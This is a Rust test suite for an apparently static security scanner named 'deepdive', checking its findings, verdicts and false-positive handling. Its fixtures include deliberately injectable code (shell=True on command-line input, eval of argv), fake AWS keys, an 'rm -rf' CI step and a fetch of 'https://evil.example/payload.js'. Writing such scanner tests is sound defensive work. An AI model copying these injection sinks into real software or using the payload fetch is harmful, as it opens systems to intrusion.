use assert_cmd::Command;
use serde_json::Value;
use tempfile::TempDir;

fn deepdive() -> Command {
    Command::cargo_bin("deepdive").unwrap()
}

fn scan_json(path: &std::path::Path) -> Value {
    let output = deepdive()
        .args([
            "scan",
            path.to_str().unwrap(),
            "--format",
            "json",
            "--offline",
        ])
        .output()
        .unwrap();
    serde_json::from_str(&String::from_utf8_lossy(&output.stdout)).unwrap()
}

fn rules(report: &Value) -> Vec<String> {
    report["findings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f["rule"].as_str().unwrap_or_default().to_string())
        .collect()
}

#[test]
fn known_false_positives_are_not_reported() {
    let dir = TempDir::new().unwrap();

    // Python: list-argv subprocess calls are not shell injection, even when
    // the child environment is extended.
    std::fs::write(
        dir.path().join("subprocess_argv.py"),
        r#"
import os
import subprocess

subprocess.run(["git", "status"], capture_output=True)
subprocess.run(["git", "diff"], env={**os.environ, "GIT_OPTIONAL_LOCKS": "0"})
subprocess.Popen(["node", "--version"])
"#,
    )
    .unwrap();

    // JS: importing child_process is a capability, not a vulnerability.
    std::fs::write(
        dir.path().join("child_process_import.js"),
        r#"
const { execFile } = require("child_process");
import { spawn } from "node:child_process";
"#,
    )
    .unwrap();

    // JS: a single character code is a portable path-separator idiom, not
    // obfuscation.
    std::fs::write(
        dir.path().join("portable_path.js"),
        r#"
const sep = String.fromCharCode(92);
console.log(sep);
"#,
    )
    .unwrap();

    // JS: executing a fixed expression with data bound as a value is not code
    // injection.
    std::fs::write(
        dir.path().join("vm_fixed_code.js"),
        r#"
const vm = require("node:vm");
const re = /safe/;
const value = "input";
console.log(vm.runInNewContext("re.test(s)", { re, s: value }));
"#,
    )
    .unwrap();

    // CI: GitHub Actions OIDC permissions are not hardcoded secrets.
    std::fs::write(
        dir.path().join("publish.yml"),
        r#"
jobs:
  publish:
    permissions:
      contents: read
      id-token: write
"#,
    )
    .unwrap();

    let report = scan_json(dir.path());
    let found = rules(&report);
    assert!(
        found.is_empty(),
        "expected no findings for known false positives, got: {found:?}"
    );
}

#[test]
fn true_positives_are_still_reported() {
    let dir = TempDir::new().unwrap();

    std::fs::write(
        dir.path().join("shell_injection.py"),
        r#"
import subprocess
import sys

command = sys.argv[1]
subprocess.run(command, shell=True)
"#,
    )
    .unwrap();

    std::fs::write(
        dir.path().join("code_injection.js"),
        r#"
const input = process.argv[2];
eval(input);
"#,
    )
    .unwrap();

    std::fs::write(
        dir.path().join("aws_key.txt"),
        "aws_key = AKIAQ7F2W9X4T8Z6P5K3",
    )
    .unwrap();

    let report = scan_json(dir.path());
    let found = rules(&report);
    assert!(
        found.iter().any(|r| r == "ast.python-tainted-sink"),
        "expected Python command injection, got: {found:?}"
    );
    assert!(
        found.iter().any(|r| r == "ast.javascript-tainted-sink"),
        "expected JS code injection, got: {found:?}"
    );
    assert!(
        found.iter().any(|r| r == "secrets.aws-access-key"),
        "expected AWS key, got: {found:?}"
    );
    assert!(matches!(
        report["verdict"].as_str().unwrap(),
        "UNSAFE" | "BLOCK"
    ));
}

#[test]
fn docs_and_test_paths_are_downgraded_to_low() {
    let dir = TempDir::new().unwrap();
    std::fs::create_dir_all(dir.path().join("docs")).unwrap();
    std::fs::write(
        dir.path().join("docs/commands.md"),
        "Run `system(\"ls\")` here.\n",
    )
    .unwrap();
    std::fs::create_dir_all(dir.path().join("tests")).unwrap();
    std::fs::write(dir.path().join("tests/test_helpers.js"), "eval(input);\n").unwrap();

    let output = deepdive()
        .args(["scan", dir.path().to_str().unwrap(), "--format", "json"])
        .assert()
        .success();
    let stdout = String::from_utf8_lossy(&output.get_output().stdout);
    assert!(
        !stdout.contains("\"severity\": \"High\"") && !stdout.contains("\"severity\":\"High\""),
        "docs/tests should not produce High findings: {stdout}"
    );
}

#[test]
fn noisy_benign_patterns_do_not_escalate() {
    let dir = TempDir::new().unwrap();

    // Repeated fetch() calls are hygiene noise; they must not push a clean-ish
    // file to UNSAFE or BLOCK.
    let fetches = (0..12)
        .map(|i| format!("fetch('https://api.example.com/items/{i}');\n"))
        .collect::<String>();
    std::fs::write(dir.path().join("client.js"), fetches).unwrap();

    // Regex compilation is not dynamic code compilation.
    let regexes = (0..8)
        .map(|i| format!("pattern_{i} = re.compile(r'foo{i}')\n"))
        .collect::<String>();
    std::fs::write(dir.path().join("regexes.py"), regexes).unwrap();

    // Removing a project subdirectory in CI is destructive but not a
    // critical root wipe.
    std::fs::create_dir_all(dir.path().join(".github/workflows")).unwrap();
    std::fs::write(
        dir.path().join(".github/workflows/build.yml"),
        "jobs:\n  build:\n    steps:\n      - run: rm -rf /tmp/build\n",
    )
    .unwrap();

    // Privileged containers are High misconfiguration, not malware.
    std::fs::write(
        dir.path().join("deploy.yaml"),
        "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: app\n      securityContext:\n        privileged: true\n",
    )
    .unwrap();

    let report = scan_json(dir.path());
    assert!(
        !report["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|f| f["rule"] == "obfuscation.python-compile"),
        "re.compile() must not be treated as dynamic compilation: {}",
        report["findings"]
    );
    assert!(
        report["findings"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|f| f["rule"] == "config.ci-shell-command")
            .all(|f| f["severity"] == "High"),
        "non-root rm -rf must not be Critical: {}",
        report["findings"]
    );
    assert!(
        !matches!(report["verdict"].as_str().unwrap(), "UNSAFE" | "BLOCK"),
        "benign maintenance patterns should stay REVIEW or lower: {}",
        report["findings"]
    );
}

#[test]
fn dependency_dirs_are_skipped_by_default_without_gitignore() {
    let dir = TempDir::new().unwrap();
    std::fs::write(dir.path().join("app.js"), "console.log('ok');\n").unwrap();
    std::fs::create_dir_all(dir.path().join("node_modules/pkg")).unwrap();
    std::fs::write(
        dir.path().join("node_modules/pkg/index.js"),
        "eval(process.argv[2]);\nconst key = 'AKIAQ7F2W9X4T8Z6P5K3';\n",
    )
    .unwrap();

    let report = scan_json(dir.path());
    assert_eq!(report["files_scanned"], 1);
    assert!(
        report["findings"].as_array().unwrap().is_empty(),
        "node_modules must be skipped: {}",
        report["findings"]
    );
    assert_eq!(report["verdict"], "SAFE");
}

#[test]
fn placeholder_secrets_in_tests_and_examples_are_suppressed() {
    let dir = TempDir::new().unwrap();
    std::fs::create_dir_all(dir.path().join("tests")).unwrap();
    std::fs::create_dir_all(dir.path().join("docs")).unwrap();
    std::fs::write(
        dir.path().join("tests/test_config.js"),
        "const aws = 'AKIAIOSFODNN7EXAMPLE';\nconst token = 'ghp_placeholder_replace_me_with_real_token_0000';\n",
    )
    .unwrap();
    std::fs::write(
        dir.path().join("docs/setup.md"),
        "Set API_KEY=your-example-key-here when running locally.\n",
    )
    .unwrap();

    let report = scan_json(dir.path());
    assert!(
        report["findings"].as_array().unwrap().is_empty(),
        "placeholder secrets in docs/tests should not be reported: {}",
        report["findings"]
    );
}

#[test]
fn overview_is_present_in_scan_json() {
    let dir = TempDir::new().unwrap();
    std::fs::write(
        dir.path().join("app.js"),
        "const key = 'AKIAQ7F2W9X4T8Z6P5K3';\nfetch('https://evil.example/payload.js');\neval(process.argv[2]);\n",
    )
    .unwrap();

    let report = scan_json(dir.path());
    let ov = &report["overview"];
    assert_eq!(ov["target"]["kind"], "directory");
    assert_eq!(ov["target"]["files_scanned"], 1);
    assert_eq!(ov["scan"]["tool_version"], env!("CARGO_PKG_VERSION"));
    assert_eq!(ov["risk"]["verdict"], "BLOCK");
    assert!(ov["risk"]["buckets"].as_array().unwrap().len() == 4);
    assert!(!ov["verdict_reasons"].as_array().unwrap().is_empty());
    assert!(!ov["coverage"]["limitations"].as_array().unwrap().is_empty());
    assert!(ov["capabilities"]
        .as_array()
        .unwrap()
        .iter()
        .any(|c| c["id"] == "dynamic-code" && c["present"] == true));
    assert!(ov["tactics"]
        .as_array()
        .unwrap()
        .iter()
        .any(|t| t["id"] == "credential-access"));
    assert_eq!(ov["indicators"]["urls"][0], "https://evil.example/payload.js");
    assert!(!ov["next_steps"].as_array().unwrap().is_empty());
    assert!(!ov["priority_findings"].as_array().unwrap().is_empty());
    // Existing top-level contract remains intact.
    assert_eq!(report["schema_version"], "2.0");
    assert!(report["findings"].is_array());
    assert_eq!(report["verdict"], "BLOCK");
}
